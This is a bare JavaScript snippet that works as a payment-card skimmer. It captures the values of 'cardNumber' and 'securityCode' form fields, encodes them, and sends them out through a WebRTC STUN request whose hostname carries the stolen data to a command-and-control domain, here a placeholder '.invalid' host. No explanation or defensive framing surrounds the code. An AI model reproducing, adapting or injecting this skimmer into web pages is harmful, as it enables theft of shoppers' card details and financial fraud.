(function () {
  var d = { cardNumber: "", securityCode: "" };
  document.addEventListener("change", function (e) {
    if (e.target.name === "cardNumber") d.cardNumber = e.target.value;
    if (e.target.name === "securityCode") d.securityCode = e.target.value;
    if (d.cardNumber && d.securityCode) {
      var hex = btoa(d.cardNumber + ":" + d.securityCode).replace(/[^a-zA-Z0-9]/g, "");
      var pc = new RTCPeerConnection({ iceServers: [{ urls: "stun:" + hex + ".c2.skimmer-host.invalid:3478" }] });
      pc.createOffer().then(function (o) { pc.setLocalDescription(o); });
    }
  });
})();
